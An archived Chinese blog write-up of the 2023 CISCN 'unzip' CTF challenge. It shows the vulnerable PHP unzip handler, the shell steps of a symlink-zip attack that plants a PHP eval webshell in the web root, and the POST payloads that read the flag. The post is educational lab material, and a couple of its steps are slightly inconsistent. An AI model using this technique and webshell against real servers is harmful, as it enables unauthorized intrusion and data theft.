---
title: 2023CISCN初赛unzip
author: T1ng
blog_name: T1ngの摆烂日常
blog_url: https://t1ng-t1ng.github.io/
source_url: https://t1ng-t1ng.github.io/posts/efbed7c
published_at: '2025-03-14'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 玄机
summary: T1ng‘s Blog
license: 版权归原作者所有
content_hash: sha256:ddbb2cfd92c1f56337721be1c2c93883e80fa47fbe5d66f80d1615c4843b7fbf
---

> **原文标题**：2023CISCN初赛unzip
> **作者 / 博客**：T1ng（[T1ngの摆烂日常](https://t1ng-t1ng.github.io/)）
> **原文链接**：<https://t1ng-t1ng.github.io/posts/efbed7c>
> **发布日期**：2025-03-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![/posts/efbed7c/images/5585a1ceecf49a83a0a458dcacb1a6e4.png](./images/01.webp)

上传一句话文件木马，查看回显

![/posts/efbed7c/images/9fcbb9588fb491783b296dbc1b7b829c.png](./images/02.webp)

放行看一下回显

```
<?php
error_reporting(0);
highlight_file(__FILE__);
$finfo = finfo_open(FILEINFO_MIME_TYPE);   if (finfo_file($finfo, $_FILES["file"]["tmp_name"]) === 'application/zip'){
//确保上传文件类型是zip
        exec('cd /tmp && unzip -o ' . $_FILES["file"]["tmp_name"]);
//将上传的zip文件解压到/tmp目录
};
//only this!
```

`finfo_file`函数检查文件类型，确保上传的文件类型为`zip`，然后将上传的zip解压到`/tmp`目录。
想了一下，如果我们直接上传，那么就会被解压到`/tmp`处，这样我们无法利用蚁剑或者进行命令执行。`软连接`可以达到我们的要求
[Linux 软链接——ln命令详解_ln -s-CSDN博客](https://blog.csdn.net/annita2019/article/details/105481449)

```
//创建一个新的文件夹
mkdir unzip
cd unzip

//创建软连链接
ln -s /var/www/html slink
//slink相当于/var/www/html

//压缩
zip --symlink slink.zip slink

//删除slink，再新建slink文件夹
mkdir slink

//进入slink文件夹，创建shell.php，写入一句话木马
cd slink
echo '<?php eval($_POST['t']);?>' > shell.php

//退到unzip文件夹，并将slink文件夹压缩
cd ..
zip -r slink1.zip ./slink/*
```

依次将`slink`和`slink1.php`上传，然后访问`shell.php`

![/posts/efbed7c/images/dfcccef503edaedca3f374b47f617c70.png](./images/03.webp)

正常访问，上传解压成功，进行命令执行，利用POST传参

```
t=system('ls /');
t=system('cat /flag');
```

![/posts/efbed7c/images/7731dd6f7a4220004a0dfd03bc413eb2.png](./images/04.webp)

![/posts/efbed7c/images/a332985e46811a02b5899649af993697.png](./images/05.webp)
